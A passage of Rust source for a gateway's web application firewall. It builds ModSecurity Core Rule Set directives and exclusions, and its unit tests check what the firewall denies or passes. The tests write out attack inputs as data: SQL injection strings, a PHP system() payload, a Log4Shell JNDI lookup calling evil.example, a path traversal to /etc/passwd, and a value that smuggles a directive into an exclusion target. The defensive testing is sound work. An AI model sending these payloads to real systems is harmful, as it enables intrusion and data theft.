SecRule MULTIPART_UNMATCHED_BOUNDARY "@eq 1" "id:200004,phase:2,t:none,log,deny,msg:'Multipart parser detected a possible unmatched boundary.',severity:2"
SecRule MULTIPART_PART_HEADERS "@rx (?i)\bname\s*=\s*\x22(?:[^\x22\x5c]|\x5c.)*?\x5c?\bfilename\*?\s*=" "id:200016,phase:2,t:none,log,deny,status:400,msg:'Multipart: filename parameter inside a quoted part name',severity:2"
"#;

/// Two causes of most clean requests denied at paranoia level 1, made
/// narrower for scope All. test/waf/score.py measures what they let through.
///
/// - 200020: Akamai Bot Manager's cookie looks like a Unix command to 932270
///   (`~-1`). Left out only when the whole value has the cookie's format, so
///   that anything added to it is still looked at, and only when there is
///   one, as the exception is by name.
/// - 200021: text/plain, allowed by [`CONTENT_TYPES`], is read as a form, so
///   that the rules see what is in it. JSON sent as text/plain is seen as one
///   long field name or value.
const FALSE_POSITIVE_RULES: &str = r#"
SecRule &REQUEST_COOKIES:_abck "@eq 1" "id:200020,phase:1,pass,t:none,nolog,chain"
SecRule REQUEST_COOKIES:_abck "@rx ^[0-9A-Fa-f]{32}~-?[0-9]{1,3}~[0-9A-Za-z+/=]{40,}~[0-9A-Za-z+/=~|\-]*$" "t:none,ctl:ruleRemoveTargetById=932270;REQUEST_COOKIES:_abck"
SecRule REQUEST_HEADERS:Content-Type "@rx (?i)^text/plain" "id:200021,phase:1,pass,t:none,nolog,ctl:requestBodyProcessor=URLENCODED"
"#;

/// The ModSecurity directives of a profile. The engine always blocks:
/// [`Waf::detection_only`] decides what becomes of a verdict, so that a
/// profile in detection logs the rules that would have denied.
fn directives(p: &WafProfile, crs: &Crs) -> Result<String, String> {
    let dir = crs.dir.to_str().ok_or("the Core Rule Set directory is not UTF-8")?;
    if dir.contains(['"', '*', '?', '[']) || dir.chars().any(char::is_whitespace) {
        return Err(format!("{dir}: unsupported characters in the Core Rule Set directory"));
    }
    let paranoia = p.paranoia_level.clamp(1, 4);
    let mut d = String::new();
    // Writing to a String cannot fail.
    let _ = writeln!(d, "SecRuleEngine On\nSecRequestBodyAccess On");
    if crs.unicode_map {
        // Code page 20127 (US-ASCII), as ModSecurity's modsecurity.conf.
        let _ = writeln!(d, "SecUnicodeMapFile {dir}/unicode.mapping 20127");
    }
    d.push_str(BODY_RULES.trim_start());
    let _ = writeln!(d, "Include {dir}/crs-setup.conf");
    let _ = writeln!(
        d,
        "SecAction \"id:900000,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:tx.blocking_paranoia_level={paranoia}\""
    );
    // The rules read XML attributes too: the Core Rule Set's 4.25 LTS leaves
    // that off unless this is set, and a payload in one would pass.
    let _ = writeln!(
        d,
        "SecAction \"id:900510,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:tx.crs_xml_attr_inspect=1\""
    );
    let rce = p.scope() == WafScope::Rce;
    let _ = writeln!(
        d,
        "SecAction \"id:900220,phase:1,pass,t:none,nolog,tag:'OWASP_CRS',setvar:'tx.allowed_request_content_type={CONTENT_TYPES}'\""
    );
    if !rce {
        d.push_str(FALSE_POSITIVE_RULES.trim_start());
    }
    let _ = writeln!(d, "Include {dir}/rules/REQUEST-*.conf");
    if rce {
        for ids in crs.rce_out.chunks(64) {
            let ids: Vec<String> = ids.iter().map(u32::to_string).collect();
            let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
        }
        // Akamai Bot Manager's cookie looks like a Unix command to 932270:
        // 85% of the clean requests it denied in the measurements.
        let _ = writeln!(d, "SecRuleUpdateTargetById 932270 \"!REQUEST_COOKIES:_abck\"");
    }
    // A rule runs when one of its technologies is listed: some are for
    // both Unix and Windows.
    let without: Vec<WafTechnology> = p.without().collect();
    let removed: Vec<String> = crs
        .technologies
        .iter()
        .filter(|(_, techs)| techs.iter().all(|t| without.contains(t)))
        .map(|(id, _)| id.to_string())
        .collect();
    for ids in removed.chunks(64) {
        let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
    }
    for e in &p.exclusions {
        exclusion(&mut d, e)?;
    }
    Ok(d)
}

/// An exclusion's directives. The controller's CRD validates the same.
fn exclusion(d: &mut String, e: &WafExclusion) -> Result<(), String> {
    if e.rule_ids.is_empty() && e.tags.is_empty() {
        return Err("an exclusion names no rule and no tag".into());
    }
    for tag in &e.tags {
        if tag.is_empty() || tag.len() > 64 || !tag.bytes().all(|b| b.is_ascii_alphanumeric() || b"_./-".contains(&b)) {
            return Err(format!("exclusion tag {tag:?}"));
        }
    }
    let ids: Vec<String> = e.rule_ids.iter().filter(|&&id| id > 0).map(u32::to_string).collect();
    if e.target.is_empty() {
        if !ids.is_empty() {
            let _ = writeln!(d, "SecRuleRemoveById {}", ids.join(" "));
        }
        for tag in &e.tags {
            let _ = writeln!(d, "SecRuleRemoveByTag \"{tag}\"");
        }
        return Ok(());
    }
    let valid = e.target.split_once(':').is_some_and(|(collection, key)| {
        ["ARGS", "ARGS_NAMES", "REQUEST_HEADERS", "REQUEST_COOKIES", "REQUEST_COOKIES_NAMES"].contains(&collection)
            && (1..=128).contains(&key.len())
            && key.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.-".contains(&b))
    });
    if !valid {
        return Err(format!("exclusion target {:?}", e.target));
    }
    for id in &ids {
        let _ = writeln!(d, "SecRuleUpdateTargetById {id} \"!{}\"", e.target);
    }
    for tag in &e.tags {
        let _ = writeln!(d, "SecRuleUpdateTargetByTag \"{tag}\" \"!{}\"", e.target);
    }
    Ok(())
}

/// Held by tests that change the rules, which are the process's.
#[cfg(test)]
pub static TEST_RULES: Mutex<()> = Mutex::new(());

#[cfg(test)]
mod tests {
    use super::*;

    /// The Core Rule Set GW_WAF_CRS_DIR names, read once.
    fn crs() -> Result<&'static Crs, String> {
        static CRS: LazyLock<Result<Crs, String>> = LazyLock::new(|| Crs::read(&image_dir()));
        CRS.as_ref().map_err(Clone::clone)
    }

    const RULES: &str = r#"
SecRuleEngine On
SecRequestBodyAccess On
SecRule ARGS "@rx (?i)union\s+select" "id:1,phase:2,deny,status:403,t:urlDecodeUni"
SecRule REQUEST_HEADERS:User-Agent "@streq evil" "id:2,phase:1,deny,status:403"
"#;

    fn request(method: &str, target: &str, headers: &[(&str, &str)]) -> RequestHeader {
        let mut r = RequestHeader::build(method, target.as_bytes(), None).unwrap();
        for (n, v) in headers {
            r.insert_header(n.to_string(), *v).unwrap();
        }
        r
    }

    fn run(waf: &Waf, req: &RequestHeader, data: &[u8]) -> Verdict {
        let mut tx = waf.head(req, None, None, 80);
        if let Some(v) = verdict(&tx) {
            return v;
        }
        tx.append_request_body(data).unwrap();
        body(&mut tx)
    }

    fn deny(rule: &str) -> Verdict {
        Verdict::Deny { status: 403, drop: false, rules: vec![rule.into()] }
    }

    #[test]
    fn denies_what_the_rules_deny() {
        let waf = Waf::from_rules(RULES);
        let get = |t: &str| request("GET", t, &[("Host", "a.example")]);
        assert_eq!(run(&waf, &get("/?q=books"), b""), Verdict::Pass);
        assert_eq!(run(&waf, &get("/?q=1%20UNION%20SELECT%20x"), b""), deny("1"));
        assert_eq!(run(&waf, &request("GET", "/", &[("User-Agent", "evil")]), b""), deny("2"));
        let form = request("POST", "/", &[("Content-Type", "application/x-www-form-urlencoded")]);
        assert_eq!(run(&waf, &form, b"q=books"), Verdict::Pass);
        assert_eq!(run(&waf, &form, b"q=1+union+select+x"), deny("1"));
    }

    const TAGGED: &str = r#"
SecRule ARGS "@rx a" \
    "id:932100,\
    phase:2,\
    tag:'platform-unix',\
    tag:'attack-rce',\
    chain"
    SecRule ARGS "@rx b" "t:none,tag:'platform-windows'"
SecRule ARGS "@rx c" "id:932120,phase:2,tag:'platform-unix',tag:'platform-windows'"
SecRule ARGS "@rx d" "id:942100,phase:2,tag:'attack-sqli'"
SecRule ARGS "@rx e" "id:941100,phase:2,tag:'attack-xss'"
"#;

    #[test]
    fn reads_the_technologies_of_rules() {
        use WafTechnology::*;
        let got: BTreeMap<u32, Vec<WafTechnology>> = rule_technologies(TAGGED).into_iter().collect();
        let want = BTreeMap::from([(932100, vec![Unix]), (932120, vec![Unix, Windows]), (942100, vec![Sql])]);
        assert_eq!(got, want);
    }

    fn profile(without: &[WafTechnology], exclusions: Vec<WafExclusion>) -> WafProfile {
        WafProfile {
            name: "p".into(),
            paranoia_level: 2,
            without: without.iter().map(|&t| t as i32).collect(),
            exclusions,
            ..Default::default()
        }
    }

    fn crs_of(text: &str) -> Crs {
        Crs {
            dir: "/crs".into(),
            extracted: None,
            version: "test".into(),
            created: 0,
            technologies: rule_technologies(text).into_iter().collect(),
            rce_out: rce_removed(text),
            unicode_map: false,
        }
    }

    #[test]
    fn removes_rules_for_no_listed_technology() {
        use WafTechnology::*;
        let d = directives(&profile(&[Unix, Sql], vec![]), &crs_of(TAGGED)).unwrap();
        // 932120 is for Windows too, which is listed.
        assert!(d.contains("SecRuleRemoveById 932100 942100\n"), "{d}");
        assert!(d.contains("blocking_paranoia_level=2"), "{d}");
        let all = directives(&profile(&[], vec![]), &crs_of(TAGGED)).unwrap();
        assert!(!all.contains("SecRuleRemoveById"), "{all}");
    }

    #[test]
    fn writes_exclusions() {
        let ex = |ids: &[u32], tags: &[&str], target: &str| WafExclusion {
            rule_ids: ids.to_vec(),
            tags: tags.iter().map(|t| t.to_string()).collect(),
            target: target.into(),
        };
        let d = directives(
            &profile(&[], vec![ex(&[942100, 942200], &[], ""), ex(&[], &["attack-xss"], ""), ex(&[942100], &["attack-sqli"], "ARGS:q")]),
            &crs_of(TAGGED),
        )
        .unwrap();
        for line in [
            "SecRuleRemoveById 942100 942200",
            "SecRuleRemoveByTag \"attack-xss\"",
            "SecRuleUpdateTargetById 942100 \"!ARGS:q\"",
            "SecRuleUpdateTargetByTag \"attack-sqli\" \"!ARGS:q\"",
        ] {
            assert!(d.lines().any(|l| l == line), "{line} in {d}");
        }
        for bad in [ex(&[1], &[], "ARGS:q\"\nSecRuleEngine Off"), ex(&[1], &[], "TX:x"), ex(&[], &["a\" b"], ""), ex(&[], &[], "")] {
            assert!(directives(&profile(&[], vec![bad.clone()]), &crs_of(TAGGED)).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn exclusions_apply() {
        let rules = format!("{RULES}SecRuleUpdateTargetById 1 \"!ARGS:q\"\nSecRuleRemoveById 2\n");
        let waf = Waf::from_rules(&rules);
        assert_eq!(run(&waf, &request("GET", "/?q=1%20UNION%20SELECT%20x", &[]), b""), Verdict::Pass);
        assert_eq!(run(&waf, &request("GET", "/?r=1%20UNION%20SELECT%20x", &[]), b""), deny("1"));
        assert_eq!(run(&waf, &request("GET", "/", &[("User-Agent", "evil")]), b""), Verdict::Pass);
    }

    #[test]
    fn verdict_status_and_drop() {
        let rules = r#"
SecRuleEngine On
SecRule ARGS:a "@streq 1" "id:1,phase:1,deny,status:406"
SecRule ARGS:a "@streq 2" "id:2,phase:1,deny,status:200"
SecRule ARGS:a "@streq 3" "id:3,phase:1,drop"
SecRule ARGS:a "@streq 4" "id:4,phase:1,pass,log"
"#;
        let waf = Waf::from_rules(rules);
        let get = |q: &str| run(&waf, &request("GET", &format!("/?a={q}"), &[]), b"");
        assert_eq!(get("1"), Verdict::Deny { status: 406, drop: false, rules: vec!["1".into()] });
        // A status that is not an error is no answer to a denied request.
        assert_eq!(get("2"), Verdict::Deny { status: 403, drop: false, rules: vec!["2".into()] });
        assert!(matches!(get("3"), Verdict::Deny { drop: true, .. }));
        assert_eq!(get("4"), Verdict::Pass);
    }

    /// The rules see the target as the client sent it, not as the proxy
    /// normalized it for routing: `https://` merged into `https:/` would hide
    /// a remote file inclusion.
    #[test]
    fn original_target() {
        let waf = Waf::from_rules("SecRuleEngine On\nSecRule REQUEST_FILENAME \"@contains https://\" \"id:1,phase:1,deny\"\n");
        let normalized = request("GET", "/get/https:/example.com/", &[]);
        let sent = http::Uri::from_static("/get/https://example.com/");
        assert_eq!(run(&waf, &normalized, b""), Verdict::Pass);
        let tx = waf.head(&normalized, Some(&sent), None, 80);
        assert!(matches!(verdict(&tx), Some(Verdict::Deny { .. })));
    }

    /// HTTP/2 names the host in :authority: the rules see it as Host.
    #[test]
    fn authority_is_the_host() {
        let waf = Waf::from_rules("SecRuleEngine On\nSecRule REQUEST_HEADERS:Host \"@streq evil.example\" \"id:1,phase:1,deny\"\n");
        let mut h2 = RequestHeader::build("GET", b"/", None).unwrap();
        h2.set_uri(http::Uri::from_static("https://evil.example/"));
        h2.set_version(http::Version::HTTP_2);
        assert!(matches!(run(&waf, &h2, b""), Verdict::Deny { .. }));
        let h1 = request("GET", "/", &[("Host", "evil.example")]);
        assert!(matches!(run(&waf, &h1, b""), Verdict::Deny { .. }));
        assert_eq!(run(&waf, &request("GET", "/", &[("Host", "good.example")]), b""), Verdict::Pass);
    }

    /// A JSON body is parsed: its fields are ARGS.
    #[test]
    fn json_body() {
        let rules = format!("{RULES}SecRule REQUEST_HEADERS:Content-Type \"@contains json\" \"id:3,phase:1,pass,nolog,ctl:requestBodyProcessor=JSON\"\n");
        let waf = Waf::from_rules(&rules);
        let json = request("POST", "/", &[("Content-Type", "application/json")]);
        assert_eq!(run(&waf, &json, br#"{"q":"books"}"#), Verdict::Pass);
        assert_eq!(run(&waf, &json, br#"{"user":{"q":"1 union select x"}}"#), deny("1"));
    }

    /// A body that the engine cannot read whole is not passed on.
    #[test]
    fn unreadable_bodies() {
        let waf = Waf::from_rules(&format!("SecRuleEngine On\nSecRequestBodyAccess On\n{BODY_RULES}"));
        let post = |content_type: &str, data: &str| {
            let headers = [("Content-Type", content_type)];
            match run(&waf, &request("POST", "/", &headers), data.as_bytes()) {
                Verdict::Deny { status, rules, .. } => format!("{status} {}", rules.join(" ")),
                Verdict::Pass => "pass".into(),
                _ => "other".into(),
            }
        };
        let json = "application/json";
        assert_eq!(post(json, r#"{"q":"books"}"#), "pass");
        assert_eq!(post(json, r#"{"q":"books"} trailing"#), "400 200002");
        assert_eq!(post("application/vnd.api+json", "{q:1}"), "400 200002");
        assert_eq!(post("text/xml", "<a>books</a>"), "pass");
        assert_eq!(post("text/xml", r#"<!DOCTYPE a [<!ENTITY e "x">]><a>&e;</a>"#), "400 200002");
        let form = "multipart/form-data; boundary=b";
        let part = |head: &str, end: &str| format!("--b\r\nContent-Disposition: form-data; name=\"q\"{head}\r\n\r\nbooks{end}");
        assert_eq!(post(form, &part("", "\r\n--b--\r\n")), "pass");
        assert_eq!(post(form, &part("; filename=\"a.txt\"", "\r\n--b--")), "pass");
        assert_eq!(post(form, &part("", "")), "400 200002");
        assert_eq!(post(form, &part("; filename*=utf-8''a.php", "\r\n--b--\r\n")), "400 200003");
        assert_eq!(post(form, &part("", "\r\n--other\r\n")), "400 200002");
        assert_eq!(post(form, &part("", "\r\n--b--\r\n").replace("\"q\"", "\"q; filename=a.php\"")), "400 200016");
        // Any form field is read, however many
        assert_eq!(post("application/x-www-form-urlencoded", &"a=1&".repeat(5000)), "pass");
        // No body, whatever its type (an empty POST, or one passed unread)
        for t in [json, "text/xml", form, "application/x-www-form-urlencoded", "image/png"] {
            assert_eq!(post(t, ""), "pass", "{t}");
        }
    }

    fn table(names: &[&str]) -> HttpRouteTable {
        HttpRouteTable {
            rules: names
                .iter()
                .map(|n| gw_model::v1alpha1::HttpRule {
                    waf: (!n.is_empty()).then(|| WafProfile { name: n.to_string(), ..Default::default() }),
                    ..Default::default()
                })
                .collect(),
            ..Default::default()
        }
    }

    #[test]
    fn profiles_are_compiled_once_and_kept_while_named() {
        use std::cell::RefCell;
        let compiled = RefCell::new(Vec::new());
        let compile = |p: &WafProfile| {
            compiled.borrow_mut().push(p.name.clone());
            match p.name.as_str() {
                "broken" => Err("does not compile".to_string()),
                "panics" => panic!("a bug in the engine"),
                _ => Ok(Arc::new(Waf::from_rules(RULES))),
            }
        };
        let tables = [table(&["a", "b", ""]), table(&["a", "broken", "panics"])];
        let no_trial = None::<fn(&WafProfile) -> Result<Arc<Waf>, String>>;
        let active = |p: &Profiles, name: &str| p.get(name).and_then(|s| s.active());
        let first = Profiles::build_with(&tables, &Profiles::default(), compile, no_trial, |_| true);
        assert_eq!(*compiled.borrow(), ["a", "b", "broken", "panics"]);
        assert!(active(&first, "a").is_some() && active(&first, "b").is_some());
        // Not compiled: their rules answer 503. The panic stays here, rather
        // than stopping the xDS thread.
        assert!(active(&first, "broken").is_none() && active(&first, "panics").is_none());
        assert_eq!(first.compiled(), 2);

        compiled.borrow_mut().clear();
        let second = Profiles::build_with(&[table(&["a", "c"])], &first, compile, no_trial, |_| true);
        assert_eq!(*compiled.borrow(), ["c"]);
        assert!(Arc::ptr_eq(&active(&first, "a").unwrap(), &active(&second, "a").unwrap()));
        // No longer named: dropped.
        assert!(second.get("b").is_none());

        // While rules are tried out, each profile is compiled with them too.
        compiled.borrow_mut().clear();
        let third = Profiles::build_with(&[table(&["a", "d"])], &second, compile, Some(compile), |_| true);
        compiled.borrow_mut().sort();
        assert_eq!(*compiled.borrow(), ["a", "d", "d"]);
        assert!(third.get("a").unwrap().trial().is_some());
        assert_eq!(third.compiled(), 4);

        // As far as there is memory: the rules in force come first.
        let short = Profiles::build_with(&[table(&["a", "d"])], &Profiles::default(), compile, Some(compile), |sets| sets <= 3);
        assert!(active(&short, "a").is_some() && active(&short, "d").is_some());
        assert_eq!(short.compiled(), 3);
    }

    /// Rules for a rule set on disk, in a directory of its own.
    fn rules_on_disk(name: &str, custom: &str) -> Arc<Crs> {
        let dir = std::env::temp_dir().join(format!("gw-waf-{}-{name}", std::process::id()));
        std::fs::create_dir_all(dir.join("rules")).unwrap();
        std::fs::write(dir.join("crs-setup.conf"), "").unwrap();
        std::fs::write(dir.join("rules/REQUEST-942.conf"), format!("{TAGGED}{custom}")).unwrap();
        Arc::new(Crs::from_bundle(Extracted(dir), name.into(), 1).unwrap())
    }

    /// New rules reach the profiles of the configuration in use, all or
    /// none, and their files go when they do.
    #[test]
    fn rules_change_under_a_configuration() {
        let _rules = TEST_RULES.lock().unwrap_or_else(|e| e.into_inner());
        let deny_header = |v: &str, id: u32| format!("SecRule REQUEST_HEADERS:X \"@streq {v}\" \"id:{id},phase:1,deny\"\n");
        let req = |v: &str| request("GET", "/", &[("Host", "a.example"), ("X", v)]);
        let old = rules_on_disk("old", &deny_header("old", 9500001));
        let old_dir = old.dir.clone();
        enforce(old).unwrap();
        let profiles = Profiles::build(&[table(&["a", "b"])], &Profiles::default());
        let slot = profiles.get("a").unwrap();
        assert!(matches!(run(&slot.active().unwrap(), &req("old"), b""), Verdict::Deny { .. }));

        let new = rules_on_disk("new", &deny_header("new", 9500002));
        try_out(new.clone()).unwrap();
        assert_eq!(run(&slot.active().unwrap(), &req("new"), b""), Verdict::Pass, "only tried out");
        let trial = slot.trial().unwrap();
        assert!(matches!(run(&trial, &req("new"), b""), Verdict::Deny { .. }));
        // A profile that comes during the trial takes part in it.
        let profiles = Profiles::build(&[table(&["a", "c"])], &profiles);
        assert!(profiles.get("c").unwrap().trial().is_some());

        enforce(new).unwrap();
        let slot = profiles.get("a").unwrap();
        assert!(slot.trial().is_none());
        assert!(Arc::ptr_eq(&slot.active().unwrap(), &trial), "not compiled again");
        assert_eq!(run(&slot.active().unwrap(), &req("old"), b""), Verdict::Pass);
        assert!(!old_dir.exists());

        let broken = rules_on_disk("broken", "SecRule ARGS \"@noSuchOperator x\" \"id:9500003,phase:1,deny\"\n");
        let broken_dir = broken.dir.clone();
        assert!(try_out(broken.clone()).is_err() && enforce(broken).is_err());
        assert!(Arc::ptr_eq(&profiles.get("a").unwrap().active().unwrap(), &trial), "kept");
        assert!(!broken_dir.exists());
    }

    /// Without memory for two sets of every profile's rules, some are not
    /// tried out, and all of them change when the trial is over.
    #[test]
    fn a_trial_takes_the_memory_there_is() {
        let _rules = TEST_RULES.lock().unwrap_or_else(|e| e.into_inner());
        let slot = |name: &str, crs: &Crs| {
            let profile = WafProfile { name: name.into(), ..Default::default() };
            let active = ArcSwapOption::from(Some(Waf::compile(&profile, crs).unwrap()));
            Arc::new(Slot { profile, active, trial: ArcSwapOption::empty() })
        };
        let (old, new) = (rules_on_disk("short-old", ""), rules_on_disk("short-new", "SecAction \"id:9500006,phase:1,pass\"\n"));
        let slots = [slot("a", &old), slot("b", &old)];
        let count = |s: &Slot| s.active().unwrap().engine.rule_count();
        let before = count(&slots[0]);
        let mut rules = RuleSets { active: Some(old), trial: None, live: slots.iter().map(Arc::downgrade).collect() };
        rules.try_out_with(&new, |sets| sets <= 3).unwrap();
        rules.trial = Some(new.clone());
        assert!(slots[0].trial().is_some() && slots[1].trial().is_none());
        assert!(slots.iter().all(|s| count(s) == before));
        // Other rules that do not compile end neither the trial nor the rules in force.
        let broken = rules_on_disk("short-broken", "SecRule ARGS \"@noSuchOperator x\" \"id:9500007,phase:1,deny\"\n");
        assert!(rules.enforce(&broken).is_err());
        assert!(slots[0].trial().is_some() && slots.iter().all(|s| count(s) == before));
        rules.enforce(&new).unwrap();
        assert!(slots.iter().all(|s| count(s) == before + 1 && s.trial().is_none()));
    }

    #[test]
    fn checks_that_rules_deny_attacks_and_nothing_else() {
        // The engine's rules alone: a SQL injection passes.
        let e = check(&rules_on_disk("nothing", "")).unwrap_err();
        assert!(e.contains("SQL injection"), "{e}");
        let e = check(&rules_on_disk("everything", "SecAction \"id:9500004,phase:1,deny\"\n")).unwrap_err();
        assert!(e.contains("plain request"), "{e}");
        // A look-behind, which ModSecurity's PCRE has.
        let e = check(&rules_on_disk("dead", "SecRule ARGS \"@rx (?<=a)b\" \"id:9500005,phase:2,deny\"\n")).unwrap_err();
        assert!(e.contains("rule 9500005"), "{e}");
        let Ok(crs) = crs() else { return };
        check(crs).unwrap();
    }

    #[test]
    fn guarded_catches_a_panic() {
        assert_eq!(guarded(|| 1), Some(1));
        assert_eq!(guarded(|| -> u32 { panic!("a bug in the engine") }), None);
    }

    /// The real Core Rule Set, when GW_WAF_CRS_DIR names one.
    #[test]
    fn compiles_the_core_rule_set() {
        let Ok(crs) = crs() else { return };
        assert!(crs.technologies.len() > 100, "{} rules for some technology", crs.technologies.len());
        let sql_only = Waf::compile(&profile(&[WafTechnology::Php, WafTechnology::Java], vec![]), crs).unwrap();
        let attack = request("GET", "/?id=1%27%20OR%201=1--", &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")]);
        assert!(matches!(run(&sql_only, &attack, b""), Verdict::Deny { .. }));
        let clean = request("GET", "/?q=books", &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")]);
        assert_eq!(run(&sql_only, &clean, b""), Verdict::Pass);
        let no_sql = Waf::compile(&profile(&[WafTechnology::Sql], vec![]), crs).unwrap();
        assert!(no_sql.engine.rule_count() < sql_only.engine.rule_count());
    }

    /// A profile at paranoia level 1, the default.
    fn level1(without: &[WafTechnology], crs: &Crs) -> Arc<Waf> {
        let mut p = profile(without, vec![]);
        p.paranoia_level = 1;
        Waf::compile(&p, crs).unwrap()
    }

    fn crs_request(target: &str) -> RequestHeader {
        request("GET", target, &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")])
    }

    /// The rules a denied request matched: those that scored it and 949110,
    /// which compared the score with the threshold. Each once.
    #[test]
    fn crs_matched_rules() {
        let Ok(crs) = crs() else { return };
        let waf = level1(&[], crs);
        let mut tx = waf.head(&crs_request("/?id=1%20UNION%20SELECT%20password%20FROM%20users--"), None, None, 80);
        assert!(matches!(body(&mut tx), Verdict::Deny { .. }));
        let ids = matched(&tx);
        assert!(ids.iter().any(|id| id.starts_with("942")), "{ids:?}");
        assert!(ids.contains(&"949110".to_string()), "{ids:?}");
        let mut unique = ids.clone();
        unique.sort();
        unique.dedup();
        assert_eq!(unique.len(), ids.len(), "{ids:?}");
        let mut tx = waf.head(&crs_request("/?q=books"), None, None, 80);
        assert_eq!(body(&mut tx), Verdict::Pass);
        assert_eq!(matched(&tx), Vec::<String>::new());
    }

    /// The six rules for both Unix and Windows run while either is listed.
    #[test]
    fn crs_rules_for_two_technologies() {
        let Ok(crs) = crs() else { return };
        use WafTechnology::*;
        for id in [932120, 932125, 932140, 932370, 932371, 932380] {
            let mut techs = crs.technologies.get(&id).cloned().unwrap_or_default();
            techs.sort_by_key(|t| *t as i32);
            assert_eq!(techs, [Unix, Windows], "rule {id}");
        }
        let removed = |without: &[WafTechnology]| directives(&profile(without, vec![]), crs).unwrap();
        assert!(!removed(&[Unix]).contains("932120"));
        assert!(!removed(&[Windows]).contains("932120"));
        assert!(removed(&[Unix, Windows]).contains("932120"));
    }

    /// Leaving out a technology lets its attacks through, and only its.
    #[test]
    fn crs_technologies_apply() {
        let Ok(crs) = crs() else { return };
        use WafTechnology::*;
        let php = crs_request("/?q=%3C%3Fphp%20system(%24_GET%5Bc%5D)%3B%20%3F%3E");
        let sqli = crs_request("/?id=1%20UNION%20SELECT%20password%20FROM%20users--");
        let all = level1(&[], crs);
        assert!(matches!(run(&all, &php, b""), Verdict::Deny { .. }));
        let no_php = level1(&[Php], crs);
        assert_eq!(run(&no_php, &php, b""), Verdict::Pass);
        assert!(matches!(run(&no_php, &sqli, b""), Verdict::Deny { .. }));
        // In a JSON body too: the Core Rule Set parses JSON by its type.
        let json = request(
            "POST",
            "/api",
            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", "application/json")],
        );
        assert!(matches!(run(&no_php, &json, br#"{"id":"1 UNION SELECT password FROM users--"}"#), Verdict::Deny { .. }));
        let no_sql = level1(&[Sql], crs);
        assert_eq!(run(&no_sql, &json, br#"{"id":"1 UNION SELECT password FROM users--"}"#), Verdict::Pass);
    }

    /// A higher paranoia level runs more rules.
    #[test]
    fn crs_paranoia_level() {
        let Ok(crs) = crs() else { return };
        let at = |pl: u32| {
            let mut p = profile(&[], vec![]);
            p.paranoia_level = pl;
            Waf::compile(&p, crs).unwrap()
        };
        // Many SQL special characters: rule 942432 (paranoia level 4) and
        // its siblings at 2 and 3.
        let odd = crs_request("/?q=a%27b%27c%27d%27e%27f%27g%27h%27i%27j%27k%27l%27m%27n");
        assert_eq!(run(&at(1), &odd, b""), Verdict::Pass);
        assert!(matches!(run(&at(4), &odd, b""), Verdict::Deny { .. }));
    }

    /// Ordinary requests pass at the default level. At level 2 "red", a
    /// Unix command, is reason enough (rule 932236).
    #[test]
    fn crs_clean_requests() {
        let Ok(crs) = crs() else { return };
        let waf = level1(&[], crs);
        for target in ["/", "/search?q=red+shoes&page=2", "/api/v1/users/42?fields=name,email", "/static/app.3f9a.js"] {
            assert_eq!(run(&waf, &crs_request(target), b""), Verdict::Pass, "{target}");
        }
        let json = request(
            "POST",
            "/api/orders",
            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", "application/json")],
        );
        assert_eq!(run(&waf, &json, br#"{"item":"A-12","qty":2,"note":"leave at the door"}"#), Verdict::Pass);
        let shoes = crs_request("/search?q=red+shoes");
        let mut p = profile(&[], vec![]);
        p.paranoia_level = 2;
        assert!(matches!(run(&Waf::compile(&p, crs).unwrap(), &shoes, b""), Verdict::Deny { .. }));
    }

    #[test]
    fn rce_scope_directives() {
        let crs = crs_of(concat!(
            "SecRule ARGS \"@rx a\" \"id:920100,phase:2,block,tag:'attack-protocol'\"\n",
            "SecRule ARGS \"@rx a\" \"id:920420,phase:2,block,tag:'attack-protocol'\"\n",
            "SecRule ARGS \"@rx a\" \"id:930100,phase:2,block,tag:'attack-lfi'\"\n",
            "SecRule ARGS \"@rx a\" \"id:932100,phase:2,block,tag:'attack-rce'\"\n",
            "SecRule ARGS \"@rx a\" \"id:942100,phase:2,block,tag:'attack-sqli'\"\n",
        ));
        let mut p = profile(&[], vec![]);
        let all = directives(&p, &crs).unwrap();
        assert!(!all.contains("920100") && all.contains("|text/plain|"), "{all}");
        assert!(all.contains("id:200020") && all.contains("id:200021") && !all.contains("!REQUEST_COOKIES:_abck"), "{all}");
        p.scope = WafScope::Rce as i32;
        let rce = directives(&p, &crs).unwrap();
        assert!(rce.contains("SecRuleRemoveById 920100 942100\n"), "{rce}");
        assert!(rce.contains("|text/plain|") && rce.contains("!REQUEST_COOKIES:_abck"), "{rce}");
        assert!(!rce.contains("id:200020") && !rce.contains("id:200021"), "{rce}");
    }

    /// Scope RCE: RCE payloads denied, a SQL injection and a beacon not.
    #[test]
    fn crs_rce_scope() {
        let Ok(crs) = crs() else { return };
        let mut p = profile(&[], vec![]);
        p.paranoia_level = 1;
        p.scope = WafScope::Rce as i32;
        let waf = Waf::compile(&p, crs).unwrap();
        let headers = |ct| [("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", ct)];
        let form = request("POST", "/", &headers("application/x-www-form-urlencoded"));
        assert!(matches!(run(&waf, &form, b"x=<?php system('id'); ?>"), Verdict::Deny { .. }));
        let log4shell = crs_request("/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D");
        assert!(matches!(run(&waf, &log4shell, b""), Verdict::Deny { .. }));
        let java = request("POST", "/", &headers("application/x-java-serialized-object"));
        assert!(matches!(run(&waf, &java, b"\xac\xed\x00\x05sr"), Verdict::Deny { .. }));
        let traversal = crs_request("/static/..%2f..%2f..%2fetc/passwd");
        assert!(matches!(run(&waf, &traversal, b""), Verdict::Deny { .. }));
        let sqli = crs_request("/?q=1%20UNION%20SELECT%20password%20FROM%20users--");
        assert_eq!(run(&waf, &sqli, b""), Verdict::Pass);
        let beacon = request("POST", "/collect", &headers("text/plain;charset=UTF-8"));
        assert_eq!(run(&waf, &beacon, br#"{"e":"page_view","t":1765000000}"#), Verdict::Pass);
        let cookie = request(
            "GET",
            "/",
